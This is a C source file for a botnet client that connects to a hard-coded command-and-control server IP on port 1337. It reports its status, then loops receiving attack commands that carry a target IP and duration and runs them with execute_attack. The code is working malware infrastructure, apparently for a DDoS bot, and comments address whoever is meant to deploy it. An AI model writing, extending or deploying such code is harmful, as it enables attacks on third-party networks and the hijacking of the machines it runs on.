#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <signal.h>
#include "attack_parser.h"

#define C2_SERVER "159.223.171.199"  // Your C2 server IP
#define C2_PORT 1337                 // Your C2 server port

// Global socket for C2 connection
int c2_socket = -1;

// Connect to YOUR C2 server
int connect_to_c2() {
    struct sockaddr_in server_addr;
    
    c2_socket = socket(AF_INET, SOCK_STREAM, 0);
    if (c2_socket < 0) {
        return -1;
    }
    
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(C2_PORT);
    inet_pton(AF_INET, C2_SERVER, &server_addr.sin_addr);
    
    if (connect(c2_socket, (struct sockaddr*)&server_addr, sizeof(server_addr)) < 0) {
        close(c2_socket);
        c2_socket = -1;
        return -1;
    }
    
    printf("[+] Connected to C2 server: %s:%d\n", C2_SERVER, C2_PORT);
    return 0;
}

// Receive attack commands from YOUR C2 using YOUR protocol
int receive_attack_command(uint8_t* buffer, size_t max_len) {
    if (c2_socket < 0) return -1;
    
    // First receive the header to know how much data to expect
    uint8_t header[2];
    ssize_t bytes_received = recv(c2_socket, header, 2, MSG_WAITALL);
    if (bytes_received != 2) return -1;
    
    // Parse header to get full command length (your protocol)
    size_t total_len = (header[0] << 8) | header[1];
    if (total_len > max_len || total_len < 1) return -1;
    
    // Receive the full attack command
    bytes_received = recv(c2_socket, buffer, total_len, MSG_WAITALL);
    if (bytes_received != total_len) return -1;
    
    return total_len;
}

// Send bot status back to C2
void send_bot_status(const char* status) {
    if (c2_socket < 0) return;
    
    char status_msg[256];
    snprintf(status_msg, sizeof(status_msg), "BOT:%d:STATUS:%s", getpid(), status);
    
    uint16_t msg_len = strlen(status_msg);
    uint8_t header[2] = {msg_len >> 8, msg_len & 0xFF};
    
    send(c2_socket, header, 2, 0);
    send(c2_socket, status_msg, msg_len, 0);
}

// Main C2 command loop
void c2_command_loop() {
    uint8_t command_buffer[4096];
    
    while (1) {
        if (c2_socket < 0) {
            if (connect_to_c2() < 0) {
                sleep(30); // Retry every 30 seconds
                continue;
            }
            send_bot_status("ALIVE");
        }
        
        // Receive command from YOUR C2
        int cmd_len = receive_attack_command(command_buffer, sizeof(command_buffer));
        if (cmd_len < 0) {
            printf("[-] Command receive failed, reconnecting...\n");
            close(c2_socket);
            c2_socket = -1;
            sleep(10);
            continue;
        }
        
        // Parse the attack command using YOUR protocol
        AttackCommand attack;
        if (parse_attack_command(command_buffer, cmd_len, &attack) == 0) {
            printf("[+] Received attack command: type=%d, target=%s, duration=%d\n",
                   attack.attack_type, inet_ntoa(*(struct in_addr*)&attack.target_ip), 
                   attack.duration);
            
            send_bot_status("ATTACKING");
            execute_attack(&attack);
            send_bot_status("READY");
        } else {
            printf("[-] Failed to parse attack command\n");
            send_bot_status("ERROR");
        }
    }
}
